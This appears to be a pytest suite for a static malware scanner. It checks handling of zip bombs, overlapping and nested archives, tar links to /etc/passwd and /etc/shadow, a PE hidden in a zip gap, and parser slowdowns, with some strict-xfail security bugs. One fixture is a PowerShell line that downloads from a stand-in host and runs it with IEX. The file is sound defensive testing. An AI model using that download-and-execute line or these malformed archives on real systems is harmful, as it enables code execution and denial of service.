"""Archive and parser hardening (ST-01..17, ST-20..23; SECBUG-01/03/08/10).

Passing tests pin behaviour verified in the review. ``xfail(strict=True)``
tests pin open security bugs; they turn red when the bug is fixed.
"""

from __future__ import annotations

import io
import struct
import time
import tracemalloc
import zipfile

from tests.fixtures.builders import iso, ole, pe
from tests.fixtures.builders import zip as zb
from tests.security._helpers import counted, scan_json

from malscope.analyzers.builtin import analyze_bytes
from malscope.analyzers.pdf import scan_objects
from malscope.analyzers.rtf import tokenize_rtf
from malscope.core.modelkeys import PE
from malscope.safety.limits import Budget, Limits

PS1 = (
    b"$c=New-Object Net.WebClient;$s=$c.DownloadString('http://payload.invalid/a');"
    b"IEX $s;[Convert]::FromBase64String('QUFB')|Out-Null\n"
)


def _write(tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return p


# --------------------------------------------------------------------------- #
# Verified (must stay green)
# --------------------------------------------------------------------------- #


def test_st01_zip_bomb_is_flagged_and_not_inflated(tmp_path):
    report, _ = scan_json(tmp_path, _write(tmp_path, "b.zip", zb.make_zip_bomb(2 * 1024**3)))
    assert "ARC-005" in counted(report)
    assert report["analysis_incomplete"] is True


def test_st03_overlapping_entries_flagged(tmp_path):
    report, _ = scan_json(tmp_path, _write(tmp_path, "o.zip", zb.make_overlapping_zip(32)))
    assert "ARC-005" in counted(report)


def test_st08_nesting_stops_at_depth_limit(tmp_path):
    report, _ = scan_json(tmp_path, _write(tmp_path, "n.zip", zb.make_nested_zip(20)))
    assert max(a["depth"] for a in report["artifacts"]) <= 8
    assert report["analysis_incomplete"] is True
    assert report["scoring"]["verdict"] not in ("likely_benign", "no_static_evidence")


def test_st13_negative_size_tar_is_parse_failed_not_hang(tmp_path):
    t0 = time.monotonic()
    report, _ = scan_json(tmp_path, _write(tmp_path, "n.tar", zb.make_tar_negative_size()))
    assert time.monotonic() - t0 < 60
    assert report["analysis_incomplete"] is True


def test_st22_23_links_are_never_followed(tmp_path):
    tar = zb.make_tar(
        [
            zb.TarMemberSpec("link", kind="symlink", linkname="/etc/passwd"),
            zb.TarMemberSpec("h", kind="hardlink", linkname="/etc/shadow"),
            zb.TarMemberSpec("dev", kind="chr"),
            zb.TarMemberSpec("ff", kind="fifo"),
        ]
    )
    zsym = zb.make_zip([zb.ZipEntrySpec("lnk", b"/etc/passwd", compress=False, unix_mode=0o120777)])
    for name, data in (("l.tar", tar), ("l.zip", zsym)):
        report, _ = scan_json(tmp_path, _write(tmp_path, name, data))
        text = (tmp_path / f"{name}.report.json").read_text()
        assert "root:x:0" not in text
        assert len(report["artifacts"]) == 1  # link/device members are not read


def test_st16_deep_rtf_and_pdf_do_not_crash(tmp_path):
    rtf = b"{\\rtf1" + b"{" * 100_000 + b"x" + b"}" * 100_000 + b"}"
    pdf = b"%PDF-1.4\n1 0 obj\n" + b"[" * 100_000 + b"]" * 100_000 + b"\nendobj\n%%EOF"
    for name, data in (("d.rtf", rtf), ("d.pdf", pdf)):
        report, res = scan_json(tmp_path, _write(tmp_path, name, data))
        assert res.returncode == 0
        assert not [r for r in report["check_results"] if r["status"] == "error"]


# --------------------------------------------------------------------------- #
# Open security bugs
# --------------------------------------------------------------------------- #


def _zip64_tail(count: int) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for i in range(count):
            zf.writestr(f"e{i}", b"")
        zf.writestr("run.ps1", PS1 * 20)
    return buf.getvalue()


def test_control_zip_payload_is_analysed(tmp_path):
    report, _ = scan_json(tmp_path, _write(tmp_path, "c.zip", _zip64_tail(0)))
    assert {"SCR-003", "SCR-004"} <= counted(report)


def test_secbug01_entries_beyond_65535_are_analysed_or_incomplete(tmp_path):
    report, _ = scan_json(tmp_path, _write(tmp_path, "z64.zip", _zip64_tail(70_000)))
    analysed = {"SCR-003", "SCR-004"} <= counted(report)
    assert analysed or report["analysis_incomplete"] is True


def _hide_pe_before_cd(z: bytes) -> bytes:
    data = bytearray(z)
    payload = pe.make_min_pe()
    eocd = data.rfind(b"PK\x05\x06")
    cd_off = struct.unpack_from("<I", data, eocd + 16)[0]
    data[cd_off:cd_off] = payload
    struct.pack_into("<I", data, eocd + len(payload) + 16, cd_off + len(payload))
    return bytes(data)


def test_secbug08_pe_hidden_in_zip_gap_is_reported(tmp_path):
    z = zb.make_zip([zb.ZipEntrySpec("zeros.bin", bytes(8 * 1024 * 1024))])
    report, _ = scan_json(tmp_path, _write(tmp_path, "g.zip", _hide_pe_before_cd(z)))
    assert {"GEN-007", "GEN-009"} & counted(report)


def test_secbug10_ole_fat_cycle_is_a_finding_or_incomplete(tmp_path):
    report, _ = scan_json(tmp_path, _write(tmp_path, "c.doc", ole.make_cfb_with_fat_cycle()))
    # ST-14: the loop must surface as a finding (e.g. GEN-012) or as analysis_incomplete.
    assert report["analysis_incomplete"] or "GEN-012" in counted(report)


def test_secbug10_iso_directory_loop_is_a_finding_or_incomplete(tmp_path):
    data = iso.make_iso([iso.IsoFileSpec("DIR/A.TXT", b"hello")], dir_loop=True)
    report, _ = scan_json(tmp_path, _write(tmp_path, "l.iso", data))
    assert report["analysis_incomplete"] or "GEN-012" in counted(report)


def test_secbug03_rtf_template_tokenizer_is_linear():
    data = b"{\\rtf1{\\*\\template " + b"\\'41" * 20_000 + b"}}"
    t0 = time.perf_counter()
    tokenize_rtf(data, Budget(Limits()), Limits())
    assert time.perf_counter() - t0 < 1.0  # ~9 s today (O(n^2) sum over parts)


def test_secbug03_pdf_object_scan_memory_is_bounded():
    data = b"%PDF-1.4\n" + b"1 0 obj " * 3_000
    tracemalloc.start()
    try:
        scan_objects(data, Budget(Limits()))
        peak = tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()
    assert peak < 32 * 1024 * 1024  # 24 KB input -> ~190 MB today (64 KB copy per object)


def test_secbug03_pe_delay_imports_are_capped_globally():
    imports = {"big.dll": list(range(1, 65_537))}
    imports.update({f"d{i}.dll": [1] for i in range(1, 8)})
    img = bytearray(pe.make_min_pe(delay_imports=imports))
    lfanew = struct.unpack_from("<I", img, 0x3C)[0]
    opt = lfanew + 24
    ddir = opt + (112 if struct.unpack_from("<H", img, opt)[0] == 0x20B else 96)
    d_rva = struct.unpack_from("<I", img, ddir + 13 * 8)[0]
    nsec = struct.unpack_from("<H", img, lfanew + 6)[0]
    sect = opt + struct.unpack_from("<H", img, lfanew + 20)[0]
    for i in range(nsec):
        vsz, va, rsz, roff = struct.unpack_from("<IIII", img, sect + 40 * i + 8)
        if va <= d_rva < va + max(vsz, rsz):
            d_off = roff + d_rva - va
            break
    int0 = struct.unpack_from("<I", img, d_off + 16)[0]
    for i in range(1, 8):  # every descriptor re-uses the 65 536-entry name table
        struct.pack_into("<I", img, d_off + 32 * i + 16, int0)
    model = analyze_bytes(PE, bytes(img))
    assert len(model.imports) <= 65_536  # 524 288 today; 4096 descriptors -> 268 M
